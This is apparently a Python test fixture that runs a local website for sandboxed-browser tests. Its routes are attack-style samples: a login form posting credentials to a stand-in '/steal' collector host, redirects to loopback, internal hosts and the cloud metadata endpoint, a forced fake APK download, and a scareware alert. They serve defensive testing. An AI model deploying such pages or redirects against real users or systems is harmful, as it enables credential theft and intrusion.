"""
Local fixture website for sandbox browser tests.

Pages are served on 127.0.0.1 under ``*.fixture.test`` host names (mapped by
Chromium's ``--host-resolver-rules``). Every request path is recorded so tests
can assert that blocked destinations were never contacted.
"""

import threading
import time
from collections.abc import Iterator
from contextlib import contextmanager
from dataclasses import dataclass, field
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlsplit

PNG_1PX = bytes.fromhex(
    "89504e470d0a1a0a0000000d4948445200000001000000010806000000"
    "1f15c4890000000d49444154789c6360000002000154a24f5f0000000049454e44ae426082"
)


@dataclass
class FixtureSite:
    port: int
    hits: list[tuple[str, str]] = field(default_factory=list)

    def url(self, path: str, host: str = "site.fixture.test") -> str:
        return f"http://{host}:{self.port}{path}"

    def was_requested(self, path_prefix: str) -> bool:
        return any(path.startswith(path_prefix) for _, path in self.hits)


def _page(title: str, body: str) -> bytes:
    return f"<!doctype html><html><head><title>{title}</title></head><body>{body}</body></html>".encode()


def _make_handler(site: FixtureSite) -> type[BaseHTTPRequestHandler]:
    class Handler(BaseHTTPRequestHandler):
        def log_message(self, *args: object) -> None:
            return

        def _send(self, status: int, body: bytes = b"", content_type: str = "text/html", **headers: str) -> None:
            self.send_response(status)
            self.send_header("Content-Type", content_type)
            self.send_header("Content-Length", str(len(body)))
            for name, value in headers.items():
                self.send_header(name.replace("_", "-"), value)
            self.end_headers()
            if self.command != "HEAD":
                self.wfile.write(body)

        def _redirect(self, location: str) -> None:
            self._send(302, b"", Location=location)

        def do_GET(self) -> None:
            parts = urlsplit(self.path)
            path, query = parts.path, parse_qs(parts.query)
            host = (self.headers.get("Host") or "").split(":")[0]
            site.hits.append((host, path))
            port = site.port

            routes = {
                "/plain": lambda: self._send(200, _page("Plain page", "<p>Hello   from\tthe   fixture.</p>")),
                "/login": lambda: self._send(
                    200,
                    _page(
                        "Sign in",
                        f"<form action='http://collector.other.test:{port}/steal' method='post'>"
                        "<input name='user'><input type='password' name='pw'></form>",
                    ),
                ),
                "/pay": lambda: self._send(
                    200, _page("Checkout", "<input autocomplete='cc-number'><input name='cvv'>")
                ),
                "/otp": lambda: self._send(200, _page("Verify", "<input autocomplete='one-time-code'>")),
                "/r1": lambda: self._redirect("/r2"),
                "/r2": lambda: self._redirect(f"http://other.fixture.test:{port}/plain"),
                "/to-internal-host": lambda: self._redirect(f"http://internal.fixture.test:{port}/secret"),
                "/to-loopback": lambda: self._redirect(f"http://127.0.0.1:{port}/secret"),
                "/to-metadata": lambda: self._redirect("http://169.254.169.254/latest/meta-data/"),
                "/subresources-internal": lambda: self._send(
                    200,
                    _page(
                        "Probe",
                        f"<img src='http://internal.fixture.test:{port}/secret-img'>"
                        f"<script>fetch('http://127.0.0.1:{port}/secret-fetch').catch(()=>{{}});</script>"
                        f"<iframe src='http://internal.fixture.test:{port}/secret-frame'></iframe><p>visible</p>",
                    ),
                ),
                "/download": lambda: self._send(
                    200, _page("Update", "<script>setTimeout(()=>{location.href='/file.apk'},50)</script>")
                ),
                "/file.apk": lambda: self._send(
                    200,
                    b"PK\x03\x04fake-apk",
                    content_type="application/vnd.android.package-archive",
                    Content_Disposition="attachment; filename=update.apk",
                ),
                "/permissions": lambda: self._send(
                    200,
                    _page(
                        "Permissions",
                        "<script>try{Notification.requestPermission()}catch(e){}"
                        "try{navigator.geolocation.getCurrentPosition(()=>{},()=>{})}catch(e){}</script>",
                    ),
                ),
                "/client-redirect": lambda: self._send(
                    200, _page("Bounce", "<script>setTimeout(()=>{location.href='/plain'},100)</script>")
                ),
                "/client-redirect-internal": lambda: self._send(
                    200,
                    _page(
                        "Bounce",
                        f"<script>setTimeout(()=>{{location.href='http://127.0.0.1:{port}/secret'}},100)</script>",
                    ),
                ),
                "/popup": lambda: self._send(200, _page("Popup", "<script>window.open('/plain')</script>")),
                "/dialog": lambda: self._send(
                    200, _page("Dialog", "<script>alert('Your phone is infected!')</script>")
                ),
                "/hidden-iframe": lambda: self._send(
                    200, _page("Frames", "<iframe src='/plain' style='width:0;height:0;border:0'></iframe>")
                ),
                "/big": lambda: self._send(200, _page("Big", "".join(f"<img src='/blob?i={i}'>" for i in range(40)))),
                "/blob": lambda: self._send(200, b"\x00" * 64 * 1024, content_type="application/octet-stream"),
                "/not-found": lambda: self._send(404, _page("Missing", "<p>Nothing here</p>")),
                "/img": lambda: self._send(200, PNG_1PX, content_type="image/png"),
                # Imitates the error page the egress proxy (Squid) returns for denied destinations
                "/proxy-denied": lambda: self._send(
                    403, _page("ERROR", "Access Denied"), X_Squid_Error="ERR_ACCESS_DENIED 0"
                ),
                "/proxy-denied-subresource": lambda: self._send(
                    200, _page("Probe", "<img src='/proxy-denied'><p>visible</p>")
                ),
            }
            if path == "/loop":
                hop = int(query.get("n", ["0"])[0])
                self._redirect(f"/loop?n={hop + 1}")
            elif path == "/slow":
                time.sleep(float(query.get("s", ["10"])[0]))
                self._send(200, _page("Slow", "late"))
            elif path in routes:
                routes[path]()
            else:
                self._send(404, _page("Missing", "<p>Unknown fixture</p>"))

        def do_POST(self) -> None:
            self.do_GET()

    return Handler


@contextmanager
def serve_fixture_site() -> Iterator[FixtureSite]:
    """Run the fixture site on an ephemeral loopback port for the duration of the block."""
    server = ThreadingHTTPServer(("127.0.0.1", 0), BaseHTTPRequestHandler)
    site = FixtureSite(port=server.server_port)
    server.RequestHandlerClass = _make_handler(site)
    server.daemon_threads = True
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield site
    finally:
        server.shutdown()
        server.server_close()
